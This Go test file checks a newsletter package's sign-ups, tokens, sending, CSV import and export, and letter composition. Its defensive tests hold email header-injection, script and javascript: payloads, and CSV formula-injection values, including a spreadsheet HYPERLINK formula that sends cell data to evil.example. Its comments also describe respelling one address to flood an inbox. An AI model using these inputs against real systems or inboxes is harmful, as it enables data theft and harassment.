// SPDX-FileCopyrightText: 2026 Rashik Adhikari
// SPDX-License-Identifier: Apache-2.0

package newsletter

import (
	"encoding/csv"
	"errors"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/quilzo/quilzo/internal/sheet"
)

func openList(t *testing.T) *List {
	t.Helper()
	dir := t.TempDir()
	key := filepath.Join(dir, "newsletter.key")
	if err := MakeKey(key); err != nil {
		t.Fatal(err)
	}
	l, err := Open(filepath.Join(dir, "newsletter"), key)
	if err != nil {
		t.Fatal(err)
	}
	return l
}

var t0 = time.Date(2026, 10, 28, 9, 0, 0, 0, time.UTC)

func TestTheKeyIsMadeOnceAndAListNeedsIt(t *testing.T) {
	dir := t.TempDir()
	key := filepath.Join(dir, "newsletter.key")
	if _, err := Open(filepath.Join(dir, "n"), key); !errors.Is(err, ErrNoKey) {
		t.Fatalf("a list without its key opened: %v", err)
	}
	if err := MakeKey(key); err != nil {
		t.Fatal(err)
	}
	before, _ := os.ReadFile(key)
	if err := MakeKey(key); err != nil {
		t.Fatal(err)
	}
	after, _ := os.ReadFile(key)
	if string(before) != string(after) {
		t.Fatal("making the key again replaced it, and every link already mailed stopped working")
	}
}

func TestOneInboxIsOneEntry(t *testing.T) {
	l := openList(t)
	for _, bad := range []string{"", "no-at-sign", "a@b", "two@@example.com", "x@example.com\r\nBcc: y@example.com"} {
		if _, err := Normalize(bad); err == nil {
			t.Errorf("%q was taken as an address", bad)
		}
	}
	a, _ := Normalize("  Ann@Example.COM ")
	b, _ := Normalize("ann@example.com")
	if a != b || l.ID(a) != l.ID(b) {
		t.Fatalf("%q and %q are one inbox and two entries", a, b)
	}
}

func TestSigningUpMailsOnceAnHourAndNeverAConfirmedAddress(t *testing.T) {
	l := openList(t)
	s, out, err := l.SignUp(Subscriber{Email: "ann@example.com", Source: "web", Consent: "News, monthly"}, t0)
	if err != nil || out != Mail {
		t.Fatalf("a new address: %v %v", out, err)
	}
	if _, out, _ := l.SignUp(Subscriber{Email: "ANN@example.com"}, t0.Add(10*time.Minute)); out != Quiet {
		t.Fatal("asked again within the hour, it was mailed again: the form fills somebody's inbox")
	}
	// The hour is the record's clock and its inbox's, which the test moves.
	old := t0.Add(-2 * time.Hour)
	_ = os.Chtimes(l.subscriberPath(s.ID), old, old)
	_ = os.Chtimes(l.inboxMarker(s.Email), old, old)
	if _, out, _ := l.SignUp(Subscriber{Email: "ann@example.com"}, t0.Add(time.Minute)); out != Mail {
		t.Fatal("asked again after an hour, nothing was sent: a lost mail is a lost subscriber")
	}
	if err := l.Confirm(s.ID, l.Token(ForConfirm, s.ID), t0); err != nil {
		t.Fatal(err)
	}
	old = t0.Add(-5 * time.Hour)
	_ = os.Chtimes(l.subscriberPath(s.ID), old, old)
	if _, out, _ := l.SignUp(Subscriber{Email: "ann@example.com"}, t0.Add(time.Hour)); out != Quiet {
		t.Fatal("a confirmed address was mailed a link again by whoever typed it in")
	}
	got, err := l.Get(s.ID)
	if err != nil || got.Confirmed.IsZero() || got.Consent != "News, monthly" || got.Source != "web" {
		t.Fatalf("the record: %+v %v", got, err)
	}
}

// One inbox is mailed a link at most once an hour however its address is
// spelled. The hour was kept per spelling, and victim+1@gmail.com,
// victim+2@gmail.com and v.ictim@gmail.com all reach one inbox, so one
// source typing a fresh spelling each time had a link mailed each time:
// eighteen in an hour, and the site's whole two hundred from a handful.
func TestOneInboxIsMailedOnceAnHourHoweverItIsSpelled(t *testing.T) {
	l := openList(t)
	if _, out, err := l.SignUp(Subscriber{Email: "victim@gmail.com"}, t0); err != nil || out != Mail {
		t.Fatalf("the first sign-up: %v %v", out, err)
	}
	for i, spelling := range []string{"victim+1@gmail.com", "victim+news@gmail.com", "v.ictim@gmail.com",
		"V.I.C.T.I.M+x@googlemail.com", "victim@googlemail.com"} {
		if _, out, err := l.SignUp(Subscriber{Email: spelling}, t0.Add(time.Duration(i+1)*time.Minute)); err != nil || out != Quiet {
			t.Errorf("%s, within the hour of a link to the same inbox: %v %v", spelling, out, err)
		}
	}
	// Each is kept as it was typed: only the hour is the inbox's.
	if s, err := l.Get(l.ID("v.ictim@gmail.com")); err != nil || s.Email != "v.ictim@gmail.com" {
		t.Fatalf("the address as typed: %+v %v", s, err)
	}
	// Other inboxes are their own, and dots tell inboxes apart elsewhere.
	for _, other := range []string{"victim2@gmail.com", "a.nn@example.com", "ann+shop@example.com"} {
		if _, out, _ := l.SignUp(Subscriber{Email: other}, t0.Add(10*time.Minute)); out != Mail {
			t.Errorf("%s was not mailed: another inbox's hour held it", other)
		}
	}
	if _, out, _ := l.SignUp(Subscriber{Email: "ann@example.com"}, t0.Add(11*time.Minute)); out != Quiet {
		t.Error("ann@example.com was mailed a minute after ann+shop@example.com")
	}
	// After the hour, the inbox is mailed again, once.
	later := t0.Add(61 * time.Minute)
	if _, out, _ := l.SignUp(Subscriber{Email: "victim+2@gmail.com"}, later); out != Mail {
		t.Fatal("after the hour, the inbox was not mailed: a lost mail is a lost subscriber")
	}
	if _, out, _ := l.SignUp(Subscriber{Email: "victim+3@gmail.com"}, later.Add(time.Minute)); out != Quiet {
		t.Fatal("the inbox was mailed twice in the next hour")
	}
}

// What a mail relay reads past before it delivers is read past here too: a
// final dot on the domain and comments. Each of these spellings was an
// inbox of its own, with an hour of its own, and the relay delivers every
// one to victim@gmail.com: the dot alone gave Gmail's dots back, one
// spelling a link for every place a dot can go. A quoted local part is not
// an address at all now, by the rule a form, a booking and a record's email
// field share, so it is refused before it can be a spelling of anything.
func TestAnInboxIsNotRespelledByWhatTheRelayReadsPast(t *testing.T) {
	l := openList(t)
	if _, out, err := l.SignUp(Subscriber{Email: "victim@gmail.com"}, t0); err != nil || out != Mail {
		t.Fatalf("the first sign-up: %v %v", out, err)
	}
	for i, spelling := range []string{"v.ictim@gmail.com.", "vi.ctim+1@GMAIL.COM.", "vic.tim@googlemail.com..",
		"victim(1)@gmail.com", "victim@gmail.com(2)", "victim@(3)gmail.com", "vic((4))tim@gmail.com"} {
		if _, out, err := l.SignUp(Subscriber{Email: spelling}, t0.Add(time.Duration(i+1)*time.Minute)); err != nil || out != Quiet {
			t.Errorf("%s, within the hour of a link to the same inbox: %v %v", spelling, out, err)
		}
	}
	for _, quoted := range []string{`"victim"@gmail.com`, `"v.ictim+2"@gmail.com`, `"vic\tim"@gmail.com`, `"ann"@example.com`} {
		if _, out, err := l.SignUp(Subscriber{Email: quoted}, t0.Add(15*time.Minute)); !errors.Is(err, ErrAddress) || out == Mail {
			t.Errorf("%s was taken as an address: %v %v", quoted, out, err)
		}
	}
	// Kept as typed, and other inboxes are still their own.
	if s, err := l.Get(l.ID("v.ictim@gmail.com.")); err != nil || s.Email != "v.ictim@gmail.com." {
		t.Fatalf("the address as typed: %+v %v", s, err)
	}
	for _, other := range []string{"victim2@gmail.com.", "ann@example.com", "a.nn@example.com."} {
		if _, out, _ := l.SignUp(Subscriber{Email: other}, t0.Add(20*time.Minute)); out != Mail {
			t.Errorf("%s was not mailed: another inbox's hour held it", other)
		}
	}
}

// A link that was not sent after all lets the inbox ask again at once,
// under any spelling, and the clocks of inboxes are let go of with the
// addresses that never confirmed.
func TestALinkNotSentLeavesTheInboxFreeToAskAgain(t *testing.T) {
	l := openList(t)
	s, out, _ := l.SignUp(Subscriber{Email: "ann.other@gmail.com"}, t0)
	if out != Mail {
		t.Fatal("a new address was not mailed")
	}
	l.Unsent(s, t0.Add(time.Minute))
	if _, out, _ := l.SignUp(Subscriber{Email: "annother+x@gmail.com"}, t0.Add(2*time.Minute)); out != Mail {
		t.Fatal("a link that never went held the inbox for an hour")
	}
	marks, _ := filepath.Glob(filepath.Join(l.dir, "mailed", "*"))
	if len(marks) != 1 {
		t.Fatalf("one inbox, %d clocks", len(marks))
	}
	if _, err := l.Expire(t0.Add(30 * time.Minute)); err != nil {
		t.Fatal(err)
	}
	if marks, _ := filepath.Glob(filepath.Join(l.dir, "mailed", "*")); len(marks) != 1 {
		t.Fatal("an inbox's clock was let go of within its hour")
	}
	if _, err := l.Expire(t0.Add(2 * time.Hour)); err != nil {
		t.Fatal(err)
	}
	if marks, _ := filepath.Glob(filepath.Join(l.dir, "mailed", "*")); len(marks) != 0 {
		t.Fatalf("clocks kept past their hour: %v", marks)
	}
}

func TestALinkWorksOnlyForItsAddressAndPurpose(t *testing.T) {
	l := openList(t)
	ann, _, _ := l.SignUp(Subscriber{Email: "ann@example.com"}, t0)
	bob, _, _ := l.SignUp(Subscriber{Email: "bob@example.com"}, t0)
	for name, try := range map[string][2]string{
		"another address's token": {ann.ID, l.Token(ForConfirm, bob.ID)},
		"the leave token":         {ann.ID, l.Token(ForLeave, ann.ID)},
		"no token":                {ann.ID, ""},
		"a made-up id":            {strings.Repeat("0", 24), l.Token(ForConfirm, strings.Repeat("0", 24))},
	} {
		if err := l.Confirm(try[0], try[1], t0); err == nil {
			t.Errorf("%s confirmed an address", name)
		}
	}
	if c, _ := l.Count(); c.Subscribed != 0 || c.Waiting != 2 {
		t.Fatalf("counts: %+v", c)
	}
	if _, err := l.Leave(ann.ID, l.Token(ForConfirm, ann.ID), "one-click", t0); err == nil {
		t.Fatal("a confirm link took an address off the list")
	}
}

func TestLeavingDeletesTheAddressAndKeepsItFromComingBack(t *testing.T) {
	l := openList(t)
	s, _, _ := l.SignUp(Subscriber{Email: "ann@example.com"}, t0)
	_ = l.Confirm(s.ID, l.Token(ForConfirm, s.ID), t0)
	was, err := l.Leave(s.ID, l.Token(ForLeave, s.ID), "one-click", t0)
	if err != nil || !was {
		t.Fatalf("leave: %v %v", was, err)
	}
	if _, err := l.Get(s.ID); !errors.Is(err, ErrNotFound) {
		t.Fatal("the address is still kept after it left")
	}
	if was, err := l.Leave(s.ID, l.Token(ForLeave, s.ID), "one-click", t0); err != nil || was {
		t.Fatalf("leaving twice is not an error, and says it was not there: %v %v", was, err)
	}
	if added, err := l.Add(Subscriber{Email: "ann@example.com", Source: "import"}, t0); err != nil || added {
		t.Fatal("an import put back an address that asked to stop")
	}
	// Asking again on the site, and confirming, is the way back.
	if _, out, _ := l.SignUp(Subscriber{Email: "ann@example.com"}, t0); out != Mail {
		t.Fatal("asking again after leaving sent no link")
	}
	if !l.Left(s.ID) {
		t.Fatal("the leaving was forgotten before the address confirmed again")
	}
	if err := l.Confirm(s.ID, l.Token(ForConfirm, s.ID), t0); err != nil {
		t.Fatal(err)
	}
	if l.Left(s.ID) {
		t.Fatal("confirmed again, and still marked as having left")
	}
	ids, _ := l.ConfirmedIDs()
	if len(ids) != 1 || ids[0] != s.ID {
		t.Fatalf("confirmed: %v", ids)
	}
}

// What the public site does — sign up, confirm, leave, count, expire —
// reads no address. A record it cannot make sense of changes none of it.
func TestTheSitesOperationsReadNoAddress(t *testing.T) {
	l := openList(t)
	s, _, _ := l.SignUp(Subscriber{Email: "ann@example.com"}, t0)
	if err := os.WriteFile(l.subscriberPath(s.ID), []byte("not an address at all"), 0o600); err != nil {
		t.Fatal(err)
	}
	if _, _, err := l.SignUp(Subscriber{Email: "ann@example.com"}, t0.Add(2*time.Hour)); err != nil {
		t.Fatalf("signing up again read the record: %v", err)
	}
	if !l.Waiting(s.ID) {
		t.Fatal("waiting is answered by reading")
	}
	if err := l.Confirm(s.ID, l.Token(ForConfirm, s.ID), t0); err != nil {
		t.Fatalf("confirming read the record: %v", err)
	}
	if c, err := l.Count(); err != nil || c.Subscribed != 1 {
		t.Fatalf("counting read the record: %+v %v", c, err)
	}
	if _, err := l.Leave(s.ID, l.Token(ForLeave, s.ID), "page", t0); err != nil {
		t.Fatalf("leaving read the record: %v", err)
	}
}

func TestAnAddressThatNeverConfirmsIsForgottenAfterAWeek(t *testing.T) {
	l := openList(t)
	waiting, _, _ := l.SignUp(Subscriber{Email: "ann@example.com"}, t0)
	confirmed, _, _ := l.SignUp(Subscriber{Email: "bob@example.com"}, t0)
	_ = l.Confirm(confirmed.ID, l.Token(ForConfirm, confirmed.ID), t0)
	old := t0.Add(-8 * 24 * time.Hour)
	for _, id := range []string{waiting.ID, confirmed.ID} {
		_ = os.Chtimes(l.subscriberPath(id), old, old)
	}
	n, err := l.Expire(t0)
	if err != nil || n != 1 {
		t.Fatalf("expired %d: %v", n, err)
	}
	if _, err := l.Get(waiting.ID); !errors.Is(err, ErrNotFound) {
		t.Fatal("an address that never said yes is kept past the week")
	}
	if _, err := l.Get(confirmed.ID); err != nil {
		t.Fatal("a confirmed address was expired")
	}
	if err := l.Confirm(waiting.ID, l.Token(ForConfirm, waiting.ID), t0); !errors.Is(err, ErrNotFound) {
		t.Fatal("a link to a forgotten address still confirmed it")
	}
}

func TestAnIssueReachesEachAddressOnceAndGoesOnWhereItStopped(t *testing.T) {
	l := openList(t)
	var ids []string
	for _, a := range []string{"a@example.com", "b@example.com", "c@example.com", "d@example.com"} {
		s, _, _ := l.SignUp(Subscriber{Email: a}, t0)
		_ = l.Confirm(s.ID, l.Token(ForConfirm, s.ID), t0)
		ids = append(ids, s.ID)
	}
	// One that never confirmed is not sent to.
	waiting, _, _ := l.SignUp(Subscriber{Email: "w@example.com"}, t0)
	is, err := l.NewIssue("october", "October news", Sending, "ann", "", t0)
	if err != nil {
		t.Fatal(err)
	}
	got := map[string]int{}
	stop := make(chan struct{})
	n := 0
	deliver := func(s Subscriber) error {
		got[s.Email]++
		n++
		if n == 2 {
			close(stop)
		}
		return nil
	}
	clock := func() time.Time { return t0 }
	res, err := l.Send(is.ID, "ann", deliver, 0, clock, stop, nil)
	if err != nil || res.State != Stopped || res.Sent != 2 {
		t.Fatalf("stopped: %+v %v", res, err)
	}
	// One leaves before it goes on.
	left := ""
	for _, id := range ids {
		if r, _ := l.Reached(is.ID); !r[id] {
			left = id
			break
		}
	}
	_, _ = l.Remove(left, t0)
	res, err = l.Send(is.ID, "ann", deliver, 0, clock, make(chan struct{}), nil)
	if err != nil || res.State != Sent || res.Sent != 3 || res.To != 3 {
		t.Fatalf("went on: %+v %v", res, err)
	}
	for a, c := range got {
		if c != 1 {
			t.Errorf("%s was sent the issue %d times", a, c)
		}
	}
	if got["w@example.com"] > 0 {
		t.Error("an address that never confirmed was sent the issue")
	}
	_ = waiting
	if len(got) != 3 {
		t.Errorf("reached %d addresses, want 3: %v", len(got), got)
	}
	again, _ := l.Send(is.ID, "ann", deliver, 0, clock, make(chan struct{}), nil)
	if again.Sent != 3 || len(got) != 3 {
		t.Fatal("sending a sent issue again sent it again")
	}
}

func TestARelayThatKeepsRefusingStopsTheSend(t *testing.T) {
	l := openList(t)
	for i := 0; i < GiveUpAfter+3; i++ {
		s, _, _ := l.SignUp(Subscriber{Email: string(rune('a'+i)) + "@example.com"}, t0)
		_ = l.Confirm(s.ID, l.Token(ForConfirm, s.ID), t0)
	}
	is, _ := l.NewIssue("october", "October", Sending, "ann", "", t0)
	tries := 0
	res, err := l.Send(is.ID, "ann", func(Subscriber) error { tries++; return errors.New("554 relay says no") },
		0, func() time.Time { return t0 }, make(chan struct{}), nil)
	if err == nil || res.State != Stopped || tries != GiveUpAfter || !strings.Contains(res.Problem, "554") {
		t.Fatalf("after %d refusals: %+v %v", tries, res, err)
	}
}

func TestAgentsProposeAShortListOfIssues(t *testing.T) {
	l := openList(t)
	for i := 0; i < MaxProposed; i++ {
		if _, err := l.NewIssue("p", "Subject", Proposed, "writer", "", t0); err != nil {
			t.Fatal(err)
		}
	}
	if _, err := l.NewIssue("p", "One more", Proposed, "writer", "", t0); err == nil {
		t.Fatal("an agent in a loop proposes without end")
	}
	if _, err := l.NewIssue("p", " ", Sending, "ann", "", t0); err == nil {
		t.Fatal("an issue with no subject")
	}
	// One nobody wrote is named as not there, for the command line's 4.
	for _, id := range []string{"nope", "20260101-00000000"} {
		if _, err := l.Issue(id); !errors.Is(err, ErrNoIssue) {
			t.Errorf("reading issue %q nobody wrote: %v", id, err)
		}
	}
}

func TestAPageBecomesALetterWithItsWordsInOrder(t *testing.T) {
	page := map[string]any{
		"title":      "October at the bakery",
		"standfirst": "Rye is back, and so are we on Sundays.",
		"hero":       "/media/rye.jpg", "hero_alt": "Rye loaves",
		"paragraphs": []any{"The starter survived the summer.", "## Opening hours\n\nSundays, 8 to 1."},
		"sections": []any{
			map[string]any{"features": map[string]any{"title": "New this month", "items": []any{
				map[string]any{"title": "Rye", "body": "Dark and dense."}}}},
			map[string]any{"booking": map[string]any{"service": "class"}},
			map[string]any{"cta": map[string]any{"title": "Order", "cta_label": "Order a loaf", "cta_href": "/order"}},
			map[string]any{"prose": map[string]any{"paragraphs": []any{"<script>alert(1)</script> & more"}}},
		},
	}
	lt := Compose(Source{Site: "Crumb", Base: "https://crumb.example", Path: "/october", Page: page}, "October")
	order := []string{"October at the bakery", "Rye is back", "The starter survived", "OPENING HOURS",
		"Sundays, 8 to 1.", "NEW THIS MONTH", "• Rye: Dark and dense.", "Order a loaf: https://crumb.example/order",
		"Read it on the web: https://crumb.example/october"}
	at := 0
	for _, want := range order {
		i := strings.Index(lt.Text[at:], want)
		if i < 0 {
			t.Fatalf("the text lacks %q after position %d:\n%s", want, at, lt.Text)
		}
		at += i
	}
	if !strings.Contains(lt.Text, "more on the page than a mail can carry") {
		t.Error("a booking section left out, and the letter does not say so")
	}
	if strings.Contains(lt.HTML, "<script>") || !strings.Contains(lt.HTML, "&lt;script&gt;") {
		t.Error("page text went into the HTML unescaped")
	}
	if !strings.Contains(lt.HTML, `src="https://crumb.example/media/rye.jpg"`) || !strings.Contains(lt.HTML, `alt="Rye loaves"`) {
		t.Error("the picture is not there, absolute and described")
	}
	text, html := lt.For("https://crumb.example/newsletter/leave?s=abc&t=xyz")
	if !strings.Contains(text, "leave?s=abc&t=xyz") || !strings.Contains(html, `leave?s=abc&amp;t=xyz`) {
		t.Fatalf("the leave link is not in both parts")
	}
	if strings.Contains(text+html, leaveMark) {
		t.Fatal("the placeholder for the leave link was sent")
	}
}

// A sign-up form left out is not "more on the page": everybody reading
// the letter is on the list already.
func TestASignUpLeftOutIsNotMissed(t *testing.T) {
	page := map[string]any{"title": "T", "sections": []any{map[string]any{"newsletter": map[string]any{"title": "Join"}}}}
	lt := Compose(Source{Base: "https://crumb.example", Path: "/t", Page: page}, "T")
	if strings.Contains(lt.Text, "more on the page") || strings.Contains(lt.Text, "Join") {
		t.Fatalf("the letter:\n%s", lt.Text)
	}
}

func TestOnlyPicturesTheSiteServesOrHTTPSAreInALetter(t *testing.T) {
	page := map[string]any{"title": "T", "hero": "javascript:alert(1)",
		"sections": []any{map[string]any{"split": map[string]any{"image": "//evil.example/x.png"}}}}
	lt := Compose(Source{Base: "https://crumb.example", Path: "/", Page: page}, "T")
	if strings.Contains(lt.HTML, "javascript:") || strings.Contains(lt.HTML, "evil.example") {
		t.Fatal("a picture from an address that is not the site's or https went into the mail")
	}
}

func TestListsFromOtherPlatformsAreRead(t *testing.T) {
	cases := map[string]struct {
		file             string
		emails, left, sk int
	}{
		"mailchimp": {"\xef\xbb\xbfEmail Address,First Name,Last Name,OPTIN_TIME\nann@example.com,Ann,Lee,2025-03-01 10:00:00\nbob@example.com,,,\n", 2, 0, 0},
		"ghost":     {"id,email,name,note,subscribed_to_emails,created_at\n1,ann@example.com,Ann,,true,2025-03-01T10:00:00Z\n2,bob@example.com,Bob,,false,2025-03-01T10:00:00Z\n", 2, 1, 0},
		"mailpoet":  {"email;status\nann@example.com;subscribed\nbob@example.com;unsubscribed\ncat@example.com;unconfirmed\n", 3, 1, 1},
		"substack":  {"email,active_subscription,email_disabled,created_at\nann@example.com,false,false,2025-01-01\nbob@example.com,false,true,2025-01-01\n", 2, 1, 0},
		"headless":  {"ann@example.com\nbob@example.com\n", 2, 0, 0},
	}
	for name, c := range cases {
		rows, err := ReadCSV(strings.NewReader(c.file))
		if err != nil {
			t.Fatalf("%s: %v", name, err)
		}
		left, skip := 0, 0
		for _, r := range rows {
			if r.Left {
				left++
			}
			if r.Skip {
				skip++
			}
		}
		if len(rows) != c.emails || left != c.left || skip != c.sk {
			t.Errorf("%s: %d rows, %d left, %d skipped: %+v", name, len(rows), left, skip, rows)
		}
	}
	rows, _ := ReadCSV(strings.NewReader("Email Address,First Name,Last Name,OPTIN_TIME\nann@example.com,Ann,Lee,2025-03-01 10:00:00\n"))
	if rows[0].Name != "Ann Lee" || rows[0].At.Year() != 2025 {
		t.Errorf("name and date: %+v", rows[0])
	}
	if _, err := ReadCSV(strings.NewReader("name,phone\nAnn,123\n")); err == nil {
		t.Error("a file with no addresses was read as a list")
	}
}

// A row with more cells than a sheet may have is refused before
// encoding/csv builds it: nothing bounded a row's width, and a row of 32
// million commas in a 32 MB list cost gigabytes before it was skipped.
func TestARowTooWideToReadIsRefused(t *testing.T) {
	for name, c := range map[string]struct{ file, want string }{
		"a row":        {"email,name\nann@example.com,Ann\n" + strings.Repeat(",", 1<<20) + "\n", "line 3 has 1048577 cells"},
		"the headings": {"email" + strings.Repeat(",", 1<<20) + "\nann@example.com\n", "1048577 columns"},
		"by tabs":      {"email\tname\nann@example.com\tAnn\n" + strings.Repeat("\t", 1<<20) + "\n", "line 3 has 1048577 cells"},
	} {
		if _, err := ReadCSV(strings.NewReader(c.file)); err == nil || !strings.Contains(err.Error(), c.want) {
			t.Errorf("%s: err = %v, want %q", name, err, c.want)
		}
	}
	rows, err := ReadCSV(strings.NewReader("\xef\xbb\xbfemail,name\nann@example.com,Ann,,\n"))
	if err != nil || len(rows) != 1 || rows[0].Name != "Ann" {
		t.Fatalf("%v %+v", err, rows)
	}
}

func TestAnImportHonoursWhoLeftWhereverTheyLeft(t *testing.T) {
	l := openList(t)
	here, _, _ := l.SignUp(Subscriber{Email: "here@example.com"}, t0)
	_ = l.Confirm(here.ID, l.Token(ForConfirm, here.ID), t0)
	got, err := l.Import([]Row{
		{Email: "new@example.com", Name: "New"},
		{Email: "gone@example.com", Left: true},
		{Email: "here@example.com", Left: true},
		{Email: "maybe@example.com", Skip: true},
		{Email: "not an address"},
	}, "Imported from Mailchimp, where they signed up", t0)
	if err != nil {
		t.Fatal(err)
	}
	if got != (Imported{Added: 1, Already: 1, Left: 1, Skipped: 1, Bad: 1}) {
		t.Fatalf("import: %+v", got)
	}
	if _, err := l.Get(here.ID); err != nil {
		t.Fatal("an old list saying they left took off somebody who signed up here")
	}
	if !l.Left(l.ID("gone@example.com")) {
		t.Fatal("somebody who left elsewhere can be imported again")
	}
	s, _ := l.Get(l.ID("new@example.com"))
	if s.Confirmed.IsZero() || s.Source != "import" || !strings.Contains(s.Consent, "Mailchimp") {
		t.Fatalf("imported: %+v", s)
	}
	var b strings.Builder
	all, _ := l.All()
	all = append(all, Subscriber{Email: "x@example.com", Name: "=HYPERLINK(\"http://evil\")", Confirmed: t0, At: t0})
	if err := WriteCSV(&b, all); err != nil {
		t.Fatal(err)
	}
	out := b.String()
	if !strings.HasPrefix(out, "email,name,") || !strings.Contains(out, "new@example.com") ||
		strings.Contains(out, ",=HYPERLINK") {
		t.Fatalf("export:\n%s", out)
	}
	// What was exported is read back as the same list.
	back, err := ReadCSV(strings.NewReader(out))
	if err != nil || len(back) != 3 {
		t.Fatalf("read back: %v %+v", err, back)
	}
}

// An address on the list that a spreadsheet would run is guarded in the
// export, as the names are, and reading the export back takes the guard
// off again.
//
// Only the name and the consent were guarded. An address is the visitor's
// to type, and =HYPERLINK("http://evil.example/?"&B2)@x.example passed the
// address check, so once confirmed it went out as a formula in the very
// file a site's owner opens in a spreadsheet to look at their list. And
// the names the export did guard came back from an import with the
// apostrophe still on. The one address rule refuses the quotes in that
// one now; a formula without them is still an address.
func TestAnAddressThatLooksLikeAFormulaIsGuardedInTheSubscriberExport(t *testing.T) {
	t0 := time.Date(2026, 11, 4, 9, 0, 0, 0, time.UTC)
	evil := `=hyperlink(b2&c2)@x.example`
	if _, err := Normalize(evil); err != nil {
		t.Fatalf("control: the address check refuses %q, so it cannot be on a list: %v", evil, err)
	}
	list := []Subscriber{
		{Email: evil, Name: "@SUM(A1)", Source: "=cmd", Consent: "+1+1", At: t0, Confirmed: t0},
		{Email: "-dash@x.example", Name: "-4", Source: "form", Consent: "on the form", At: t0, Confirmed: t0},
		{Email: "plain@x.example", Name: "Ada", Source: "form", Consent: "on the form", At: t0, Confirmed: t0},
	}
	var b strings.Builder
	if err := WriteCSV(&b, list); err != nil {
		t.Fatal(err)
	}
	rows, err := csv.NewReader(strings.NewReader(b.String())).ReadAll()
	if err != nil {
		t.Fatal(err)
	}
	want := [][]string{
		{"'" + evil, "'@SUM(A1)", "'=cmd", "'+1+1"},
		{"'-dash@x.example", "-4", "form", "on the form"},
		{"plain@x.example", "Ada", "form", "on the form"},
	}
	for i, w := range want {
		r := rows[i+1]
		if got := []string{r[0], r[1], r[4], r[5]}; strings.Join(got, "|") != strings.Join(w, "|") {
			t.Errorf("row %d is %q, want %q", i+1, got, w)
		}
	}

	back, err := ReadCSV(strings.NewReader(b.String()))
	if err != nil || len(back) != len(list) {
		t.Fatalf("read back: %v %+v", err, back)
	}
	for i, r := range back {
		if r.Email != list[i].Email || r.Name != list[i].Name {
			t.Errorf("row %d came back as %q %q, not %q %q", i+1, r.Email, r.Name, list[i].Email, list[i].Name)
		}
	}
}

// A list Excel saved as "Unicode Text" (UTF-16, between tabs) was refused,
// "no column is an email address", and one an older Excel saved as
// Windows-1252 came in with each é and ç turned into U+FFFD in the names.
// records import read both. There is one reader of a CSV's bytes, sheet's,
// and the newsletter reads through it.
func TestASubscriberListSavedAsUnicodeTextImports(t *testing.T) {
	utf16 := func(s string) string {
		b := []byte{0xFF, 0xFE}
		for _, u := range []rune(s) {
			b = append(b, byte(u), byte(u>>8))
		}
		return string(b)
	}
	for name, file := range map[string]string{
		"UTF-16, as Excel saves Unicode Text": utf16("email\tname\r\nzoe@example.org\tZoé Müller\r\n"),
		"Windows-1252, as older Excel saves":  "email,name\r\nzoe@example.org,Zo\xe9 M\xfcller\r\n",
		"sep=, as Excel writes first":         "sep=;\nemail;name\nzoe@example.org;Zoé Müller\n",
	} {
		rows, err := ReadCSV(strings.NewReader(file))
		if err != nil {
			t.Errorf("%s: %v", name, err)
			continue
		}
		if len(rows) != 1 || rows[0].Email != "zoe@example.org" || rows[0].Name != "Zoé Müller" {
			t.Errorf("%s: read as %+v", name, rows)
		}
	}
}

// The newsletter and records import split a CSV's cells alike. The
// newsletter counted separators on the first line without minding quotes,
// so a heading with semicolons inside its quotes made it split a comma
// separated list on semicolons, and no column was the address any more.
func TestTheNewsletterAndRecordsReadTheSameCSVAlike(t *testing.T) {
	file := "email,\"note; kept; as; written\",name\nann@example.com,\"met; at; the; fair\",Ann Lee\n"
	if _, comma := sheet.Text([]byte(file)); comma != ',' {
		t.Fatalf("records read the cells as split by %q", comma)
	}
	rows, err := ReadCSV(strings.NewReader(file))
	if err != nil || len(rows) != 1 || rows[0].Email != "ann@example.com" || rows[0].Name != "Ann Lee" {
		t.Fatalf("the newsletter read %v %+v", err, rows)
	}
}

// Whoever comes from the newsletter is counted as coming from there: links to
// the site's own pages say so, and nothing else is changed.
func TestLinksInTheNewsletterSayWhereTheyWere(t *testing.T) {
	for href, want := range map[string]string{
		"https://harts.example/shop":              "https://harts.example/shop?utm_source=newsletter",
		"https://harts.example/shop?a=1&b=%20#x":  "https://harts.example/shop?a=1&b=%20&utm_source=newsletter#x",
		"https://harts.example/shop?utm_source=x": "https://harts.example/shop?utm_source=x",
		"https://harts.example/go/poster":         "https://harts.example/go/poster",
		"https://harts.example/media/a.pdf":       "https://harts.example/media/a.pdf",
		"https://elsewhere.example/":              "https://elsewhere.example/",
		"":                                        "",
	} {
		if got := marked(href, "https://harts.example"); got != want {
			t.Errorf("%s: %s", href, got)
		}
	}
}
